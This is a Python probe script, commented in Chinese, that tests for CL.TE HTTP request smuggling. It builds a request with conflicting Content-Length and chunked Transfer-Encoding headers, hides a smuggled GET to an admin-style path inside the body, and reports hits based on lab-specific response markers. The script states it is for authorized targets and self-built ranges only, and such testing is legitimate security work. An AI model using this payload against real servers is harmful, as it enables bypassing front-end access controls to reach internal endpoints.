#!/usr/bin/env python3
"""
smuggle_probe.py -u http://127.0.0.1:18090 [--out out-smg]

CL.TE 请求走私探测（stdlib only）。向【前端】发送同时携带 Content-Length 与
Transfer-Encoding: chunked 的请求：前端按 CL 转发整段，后端按 TE 解析——chunked
结束符之后的内容被后端当成下一个请求。若响应里出现第二个响应（走私端点内容），
则 desync 成立。

判定：响应同时含 BACKEND-OK（第一响应）与 SMUGGLED-ADMIN-OK（走私进去的第二响应）
→ HIT。输出 report.json（findings/hits）。仅用于已授权目标与自证靶场。
"""
import argparse, json, os, socket, sys, urllib.parse


def recv_all(sock, timeout=6):
    sock.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data


def build_payload(host_port):
    smuggled = "GET /admin-smuggled HTTP/1.1\r\nHost: " + host_port + "\r\n\r\n"
    body = "0\r\n\r\n" + smuggled          # chunked 终止符 + 走私请求
    head = ("POST / HTTP/1.1\r\nHost: " + host_port + "\r\n"
            "Content-Type: application/x-www-form-urlencoded\r\n"
            "Content-Length: " + str(len(body)) + "\r\n"
            "Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n")
    return (head + body).encode("latin-1")


def probe(url):
    u = urllib.parse.urlparse(url if "//" in url else "http://" + url)
    host = u.hostname or "127.0.0.1"
    port = u.port or 80
    s = socket.create_connection((host, port), timeout=8)
    try:
        s.sendall(build_payload("%s:%d" % (host, port)))
        resp = recv_all(s)
    finally:
        s.close()
    text = resp.decode("latin-1", "ignore")
    findings = [
        {"check": "CL.TE desync（第一响应存在）", "verdict": "HIT" if "BACKEND-OK" in text else "MISS",
         "evidence": "first response seen" if "BACKEND-OK" in text else text[:120]},
        {"check": "走私请求到达内部端点", "verdict": "HIT" if "SMUGGLED-ADMIN-OK" in text else "MISS",
         "evidence": "SMUGGLED-ADMIN-OK in second response" if "SMUGGLED-ADMIN-OK" in text else "no smuggled response"},
        {"check": "响应数量>=2（连接被复用）", "verdict": "HIT" if text.count("HTTP/1.1 200") >= 2 else "MISS",
         "evidence": str(text.count("HTTP/1.1 200")) + " responses"},
    ]
    return findings, len(resp)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True, help="前端 base URL，如 http://127.0.0.1:18090")
    ap.add_argument("--out", default="out-smg")
    args = ap.parse_args()
    findings, n = probe(args.url)
    hits = sum(1 for f in findings if f["verdict"] == "HIT")
    os.makedirs(args.out, exist_ok=True)
    with open(os.path.join(args.out, "report.json"), "w", encoding="utf-8") as f:
        json.dump({"target": args.url, "findings": findings, "hits": hits, "resp_bytes": n}, f, ensure_ascii=False, indent=1)
    for f in findings:
        print(f["verdict"] + " " + f["check"] + " - " + f["evidence"])
    print("SUMMARY hits=%d/%d" % (hits, len(findings)))
    return 0 if hits >= 2 else 1


if __name__ == "__main__":
    sys.exit(main())